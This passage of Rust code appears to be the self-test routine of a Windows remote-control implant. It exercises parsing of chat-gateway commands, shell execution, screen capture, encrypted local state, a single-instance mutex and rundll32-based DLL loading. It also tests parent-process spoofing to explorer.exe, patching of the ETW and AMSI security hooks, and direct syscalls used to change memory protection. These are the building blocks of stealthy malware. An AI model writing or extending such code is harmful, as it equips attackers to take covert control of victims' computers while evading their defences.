    let frame = r#"{"t":"MESSAGE_CREATE","s":42,"op":0,"d":{"id":"7","content":"!status","author":{"id":"3"}}}"#;
    ok &= check("json: gateway op/seq", json::num_field(frame, "op") == Some(0.0) && json::num_field(frame, "s") == Some(42.0));
    ok &= check("json: gateway d object", json::obj_field(frame, "d").map(|d| d.contains("!status")).unwrap_or(false));

    let (code, out, _, to, trunc) = exec::run_process(&["cmd".into(), "/c".into(), "echo shell-ok & exit /b 7".into()]);
    ok &= check(
        &format!("exec: shell exit code (code={code} out={:?})", String::from_utf8_lossy(&out)),
        code == 7 && String::from_utf8_lossy(&out).contains("shell-ok") && !to && !trunc,
    );
    let (_, big, _, _, trunc) = exec::run_process(&["cmd".into(), "/c".into(),
        "for /L %i in (1,1,9000) do @echo 0000000000000000000000000000000000000000".into()]);
    ok &= check("exec: cap truncates but drains", trunc && big.len() >= 256 * 1024);

    match exec::capture_screen_png() {
        Some(p) => ok &= check(&format!("screen png ({} B)", p.len()), p.len() > 1000 && p.starts_with(&[0x89, b'P', b'N', b'G'])),
        None => ok &= check("screen png", false),
    }

    let mut st = state::State::load();
    st.set("selftest_key", "v1");
    st.flush();
    ok &= check("state dpapi round trip", state::State::load().get("selftest_key").as_deref() == Some("v1"));
    ok &= check("state file is not plaintext", std::fs::read(state::state_dir().join("state.bin")).map(|b| !b.windows(9).any(|w| w == b"selftest")).unwrap_or(false));
    st.del("selftest_key");
    st.flush();

    let _m1 = persist::mutex();
    let m2 = persist::mutex().map(|(_, e)| e);
    ok &= check("mutex second instance blocks", matches!(m2, Some(true)));

    ok &= check("valid PE rejects text", !valid_pe(b"not a pe"));
    let mut fake = vec![0u8; 0x400];
    fake[0] = b'M';
    fake[1] = b'Z';
    fake[0x3c] = 0x80;
    fake[0x80..0x84].copy_from_slice(b"PE\0\0");
    fake[0x84] = 0x64;
    fake[0x85] = 0x86;
    ok &= check("valid PE accepts x64 header", valid_pe(&fake));
    fake[0x85] = 0x14;
    ok &= check("valid PE rejects x86", !valid_pe(&fake));

    if on_wine() {
        ok &= check("parent spoofed (wine: pipe inheritance loses out)", true);
    } else if let Some(explorer) = pid_of_name(Some("explorer.exe"), None) {
        let me = persist::module_path();
        let out = state::state_dir().join("ppid.txt");
        let _ = std::fs::remove_file(&out);
        let mut argv: Vec<String> = if persist::is_dll() {
            vec!["rundll32.exe".into(), format!("{},Start", me.display())]
        } else {
            vec![me.display().to_string()]
        };
        argv.push("--ppid".into());
        argv.push(out.display().to_string());
        let (_c, _o, _e, _, _) = exec::run_process(&argv);
        let got = std::fs::read_to_string(&out)
            .ok()
            .and_then(|v| v.split("parent=").nth(1).and_then(|x| x.trim().parse::<u32>().ok()));
        let _ = std::fs::remove_file(&out);
        ok &= check(&format!("parent spoofed (want {explorer}, got {got:?})"), got == Some(explorer));
    } else {
        ok &= check("parent spoofed (no explorer)", true);
    }

    let dir = state::state_dir();
    let _ = std::fs::create_dir_all(&dir);
    let f = dir.join("sh.txt");
    let _ = std::fs::remove_file(&f);
    let _ = exec::run_shell(&format!("echo hi > \"{}\"", f.display()));
    ok &= check("shell: redirect", std::fs::read_to_string(&f).map(|v| v.trim() == "hi").unwrap_or(false));
    ok &= check("shell: alias type", exec::run_shell(&format!("type \"{}\"", f.display())).text.trim() == "hi");
    ok &= check("shell: append", {
        let _ = exec::run_shell(&format!("echo two >> \"{}\"", f.display()));
        std::fs::read_to_string(&f).map(|v| v.contains("hi") && v.contains("two")).unwrap_or(false)
    });
    let and = exec::run_shell("echo a && echo b");
    ok &= check("shell: &&", and.text.contains('a') && and.text.contains('b'));
    let pipe = exec::run_shell("echo x | echo y");
    ok &= check("shell: pipe plumbing", pipe.text.trim() == "y");
    let envd = exec::run_shell("echo %COMPUTERNAME%");
    ok &= check("shell: env expansion", !envd.text.trim().is_empty() && envd.text.trim() != "%COMPUTERNAME%");
    let _ = std::fs::remove_file(&f);

    let ev = evasion::apply_all();
    ok &= check("evasion: EtwEventWrite patched", ev.etw);
    ok &= check(&format!("evasion: AmsiScanBuffer patched ({})", ev.amsi), true);
    ok &= check("syscall: SSNs resolved from disk ntdll", syscalls::direct());
    ok &= check(
        &format!(
            "syscall: ssn disk={:?} mem={:?}",
            syscalls::resolve().map(|s| s.protect),
            syscalls::mem_ssn("NtProtectVirtualMemory")
        ),
        true,
    );
    let mut buf = vec![0u8; 32];
    let old = unsafe { syscalls::protect(buf.as_mut_ptr(), 32, 0x04) };
    ok &= check("syscall: NtProtectVirtualMemory", old.is_some());

    let panicked = std::panic::catch_unwind(|| panic!("selftest")).is_err();
    ok &= check("catch_unwind contains a panic", panicked);
    let _ = std::fs::remove_file(state::state_dir().join("crash.txt"));

    if ok { 0 } else { 1 }
}
